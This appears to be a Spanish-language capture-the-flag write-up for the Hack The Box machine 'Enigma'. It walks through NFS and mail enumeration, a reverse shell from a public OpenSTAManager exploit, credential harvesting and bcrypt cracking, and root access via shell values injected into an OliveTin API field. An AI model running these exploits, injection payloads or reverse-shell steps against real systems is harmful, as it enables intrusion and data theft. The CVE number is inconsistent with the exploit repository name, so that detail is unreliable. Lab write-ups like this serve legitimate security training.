# Writeup: Enigma (Hack The Box)
Guía de resolución de la máquina "Enigma" de Hack The Box.

* **Sistema Operativo:** Linux
* **IP Objetivo:** `10.129.171.253`
* **Dominio:** `enigma.htb`

## 1. Reconocimiento y enumeración

Comenzamos realizando un escaneo de puertos con Nmap para identificar los servicios expuestos en la máquina.

```bash
nmap -sC -sV -p- -oN nmap.txt 10.129.171.253
```

Entre los servicios identificados encontramos:

| Puerto | Servicio | Versión |
|---|---|---|
| 22 | SSH | OpenSSH 9.6p1 |
| 80 | HTTP | nginx 1.24.0 |
| 110 | POP3 | Dovecot |
| 111 | RPC | rpcbind |
| 143 | IMAP | Dovecot |
| 993 | IMAPS | Dovecot |
| 995 | POP3S | Dovecot |
| 2049 | NFS | NFS |

El servicio HTTP redirige al dominio `enigma.htb`, por lo que debemos añadirlo a nuestro archivo `/etc/hosts`.

```bash
echo "10.129.171.253 enigma.htb" | sudo tee -a /etc/hosts
```

Accedemos a `http://enigma.htb/` para comenzar a enumerar la aplicación web.

## 2. Enumeración de NFS

Durante el reconocimiento identificamos el servicio NFS en el puerto 2049.

Para interactuar con este servicio instalamos las herramientas necesarias:

```bash
sudo apt update && sudo apt install nfs-common -y
```

### Identificación de recursos compartidos

Utilizamos `showmount -e` para consultar los directorios exportados por el servidor NFS.

```bash
showmount -e enigma.htb
```

Este comando permite enumerar los recursos compartidos que el servidor NFS expone y las rutas que podemos intentar montar.

Entre los recursos identificamos el directorio:

`/srv/nfs/onboarding`

### Montaje del recurso NFS

Creamos un directorio local que utilizaremos como punto de montaje:

```bash
mkdir -p /tmp/nfs_enigma
```

Montamos el recurso remoto:

```bash
sudo mount -t nfs enigma.htb:/srv/nfs/onboarding /tmp/nfs_enigma -o nolock
```

**¿Por qué tenemos una carpeta local?**

No estamos copiando manualmente los archivos del servidor. El comando `mount` conecta el recurso NFS remoto con un directorio de nuestro sistema local.

De esta manera, podemos navegar por los archivos compartidos como si estuvieran almacenados localmente.

Enumeramos su contenido:

```bash
ls -la /tmp/nfs_enigma
```

Encontramos el siguiente documento:

`New_Employee_Access.pdf`

```bash
cd /tmp/nfs_enigma
open New_Employee_Access.pdf
```

El documento contiene información de onboarding para nuevos empleados, incluyendo una contraseña inicial de acceso que utilizaremos durante la enumeración de los servicios de correo.

## 3. Enumeración de correo electrónico

Tras revisar el documento de onboarding, identificamos información que nos permite probar el acceso a las cuentas de correo de los empleados.

Añadimos un nuevo subdominio a `/etc/hosts`:

```bash
echo "10.129.171.253 mail001.enigma.htb" | sudo tee -a /etc/hosts
```

Accedemos a:

`http://mail001.enigma.htb`

Utilizando la contraseña de onboarding, conseguimos acceder a una cuenta de correo.

### Descubrimiento de nuevos subdominios

Dentro de los correos encontramos un mensaje de Sarah que contiene información sobre otro subdominio.

Lo añadimos a nuestro archivo `/etc/hosts`:

```bash
echo "10.129.171.253 support_001.enigma.htb" | sudo tee -a /etc/hosts
```

## 4. Acceso inicial - OpenSTAManager

Accedemos a la nueva aplicación:

`http://support_001.enigma.htb`

Utilizamos las credenciales obtenidas durante la enumeración del correo.


### Identificación de la vulnerabilidad

Investigando la versión y el comportamiento de la aplicación, identificamos la vulnerabilidad de inyección de comandos del sistema operativo:

**CVE-2025-69212**

La vulnerabilidad permite ejecutar comandos del sistema a través de una entrada de la aplicación que no se gestiona de forma segura.

Exploit utilizado:

```bash
git clone https://github.com/c0gnit00/CVE-2026-69212.git
```

### Preparación de la conexión inversa

En nuestra máquina atacante iniciamos un listener:

```bash
nc -lvnp 4444
```

Desde otra terminal ejecutamos el exploit con las credenciales obtenidas y nuestra dirección IP de HTB:

```bash
python3 CVE-2025-69212.py \
-u http://support_001.enigma.htb \
-U admin \
-P <CONTRASEÑA_ADMIN> \
--lhost 10.10.X.X \
--lport 4444
```

Al ejecutarse correctamente, recibimos una conexión inversa en nuestra máquina.

### Estabilización de la shell

Para obtener una terminal interactiva más funcional ejecutamos:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Presionamos `Ctrl + Z` para suspender la shell y ejecutamos en nuestra terminal local:

```bash
stty raw -echo; fg
```

Presionamos Enter y configuramos el tipo de terminal:

```bash
export TERM=xterm
```

Ya tenemos una shell interactiva en el servidor.

## 5. Movimiento lateral - Usuario haris

Una vez dentro del sistema como `www-data`, comenzamos a enumerar los archivos de configuración de la aplicación.

### Obtención de credenciales de la base de datos

Revisamos el archivo de configuración de OpenSTAManager:

```bash
cat /var/www/html/openstamanager/config.inc.php
```

Encontramos las credenciales de conexión a MySQL:

- Usuario: `brollin`
- Contraseña: `<CONTRASEÑA_DB>`
- Base de datos: `openstamanager`

### Enumeración de MySQL

Nos conectamos a la base de datos:

```bash
mysql -u brollin -p -h 127.0.0.1
```

Una vez dentro, enumeramos las bases de datos:

```sql
SHOW DATABASES;
```

Seleccionamos `openstamanager` y enumeramos sus tablas:

```sql
USE openstamanager;
SHOW TABLES;
```

Entre las tablas encontramos `zz_users`, que contiene información de los usuarios de la aplicación.

Consultamos su contenido:

```sql
SELECT * FROM zz_users;
```

Identificamos dos cuentas:

- admin
- haris

La cuenta de Haris contiene un hash de contraseña en formato bcrypt.

### Crackeo del hash

Copiamos el hash de Haris a un archivo local llamado `hash.txt`.

En nuestra máquina atacante utilizamos John the Ripper:

```bash
john --format=bcrypt --wordlist=<WORDLIST> hash.txt
```

Para consultar el resultado:

```bash
john --show --format=bcrypt hash.txt
```

Conseguimos recuperar la contraseña del usuario `haris`.

### Acceso al usuario haris

Desde nuestra shell actual cambiamos al usuario:

```bash
su haris
```

Introducimos la contraseña recuperada y comprobamos nuestro contexto:

```bash
whoami
id
```

Ya tenemos acceso como `haris`.

La primera flag se encuentra en su directorio personal:

```bash
cat /home/haris/user.txt
```

## 6. Escalada de privilegios - OliveTin

Con acceso como `haris`, comenzamos a enumerar los servicios internos del sistema.

Durante la investigación identificamos un servicio escuchando localmente en el puerto 1337.

### Identificación del servicio

Comprobamos su respuesta HTTP:

```bash
curl -v http://localhost:1337
```

También consultamos la versión del ejecutable:

```bash
/usr/local/bin/OliveTin --version
```

Identificamos que el servicio corresponde a **OliveTin**.

### Identificación de la vulnerabilidad

Investigando la versión instalada encontramos una vulnerabilidad de inyección de comandos:

**CVE-2026-27626**

PoC utilizado de referencia:

https://github.com/0xh7ml/CVE-2026-27626-PoC

### Análisis de la configuración

Revisamos el archivo de configuración de OliveTin:

```bash
cat /etc/OliveTin/config.yaml
```

En este archivo encontramos la definición de la acción `Backup Database`.

La acción utiliza varios argumentos, entre ellos:

- `db_user`
- `db_pass`
- `db_name`

El argumento `db_pass` es especialmente importante porque se incorpora al comando que ejecuta la acción.

Si el valor proporcionado no se escapa correctamente antes de utilizarse en un contexto de shell, podemos alterar la interpretación del comando e introducir instrucciones adicionales.

### Preparación del payload

Creamos un archivo JSON que contiene la acción que queremos ejecutar y sus argumentos:

```bash
cat > /tmp/payload.json <<'EOF'
{
  "actionId": "backup_database",
  "arguments": [
    {"name": "db_user", "value": "backup_svc"},
    {"name": "db_pass", "value": "x'; id > /tmp/whoami_check; echo '"},
    {"name": "db_name", "value": "production"}
  ]
}
EOF
```

Desglose del payload:

1. `actionId`: identifica la acción `backup_database` que queremos ejecutar.
2. `db_user`: proporciona el usuario utilizado para la conexión a la base de datos.
3. `db_pass`: contiene el valor manipulado que provoca la inyección de comandos.
4. `db_name`: indica la base de datos sobre la que trabaja la acción.

La parte importante es:

```bash
x'; id > /tmp/whoami_check; echo '
```

El valor introduce un separador que permite cerrar el contexto esperado por el comando original e insertar una instrucción adicional.

En este primer intento ejecutamos `id` y redirigimos su resultado a `/tmp/whoami_check`.

### Ejecución mediante la API de OliveTin

Utilizamos el endpoint `StartActionAndWait` para ejecutar la acción y esperar su resultado:

```bash
curl -s -X POST http://127.0.0.1:1337/api/StartActionAndWait \
-H "Content-Type: application/json" \
--data @/tmp/payload.json
```

La API devuelve información sobre la ejecución de la acción.

Aunque el proceso de backup termina con errores, eso no significa que nuestra inyección haya fallado.

Comprobamos el resultado:

```bash
cat /tmp/whoami_check
```

Obtenemos:

```text
uid=0(root) gid=0(root) groups=0(root)
```

**Hemos confirmado ejecución de comandos como root.**

Esto sucede porque la acción de OliveTin se ejecuta con privilegios elevados y el argumento vulnerable permite inyectar comandos en el contexto del shell.

El error de `mysqldump` y la inexistencia del directorio `/opt/backups` son secundarios: la instrucción inyectada ya se ha ejecutado.

### Obtención de la flag de root

Una vez confirmada la ejecución como root, modificamos el payload para leer la flag y guardar su contenido en un archivo temporal accesible por Haris.

```bash
cat > /tmp/payload2.json <<'EOF'
{
  "actionId": "backup_database",
  "arguments": [
    {"name": "db_user", "value": "backup_svc"},
    {"name": "db_pass", "value": "x'; cat /root/root.txt > /tmp/root_flag.txt; chmod 644 /tmp/root_flag.txt; echo '"},
    {"name": "db_name", "value": "production"}
  ]
}
EOF
```

Ejecutamos nuevamente la acción:

```bash
curl -s -X POST http://127.0.0.1:1337/api/StartActionAndWait \
-H "Content-Type: application/json" \
--data @/tmp/payload2.json
```

El comando inyectado realiza tres operaciones:

1. Lee `/root/root.txt`.
2. Redirige su contenido a `/tmp/root_flag.txt`.
3. Modifica los permisos del archivo temporal para que Haris pueda leerlo.

Finalmente recuperamos la flag:

```bash
cat /tmp/root_flag.txt
```

Con esto completamos la escalada de privilegios y obtenemos acceso al contenido de la flag de root.

---

## 7. Referencias

- OpenSTAManager: https://github.com/devcode-it/openstamanager
- CVE-2025-69212: https://github.com/c0gnit00/CVE-2026-69212
- CVE-2026-27626: https://github.com/0xh7ml/CVE-2026-27626-PoC
- OliveTin: https://github.com/OliveTin/OliveTin
```
